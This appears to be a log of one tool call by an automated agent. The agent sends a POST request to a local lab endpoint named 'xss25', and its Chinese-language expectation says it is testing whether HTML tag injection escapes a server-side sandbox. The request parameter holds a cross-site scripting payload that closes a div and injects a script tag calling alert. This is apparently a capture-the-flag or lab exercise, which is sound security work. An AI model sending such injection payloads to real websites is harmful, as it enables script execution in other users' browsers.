# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, 测试HTML标签注入是否绕过服务端JS沙箱直接在浏览器context执行","directly_call_identifier":"post_html_injection_script","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"POST","post-params":"solution=\u003c/div\u003e\u003cscript\u003ealert(\"XSS\")\u003c/script\u003e","redirect-times":0,"show-request":"yes","timeout":10,"url":"http://127.0.0.1:32776/xss25"}}
```

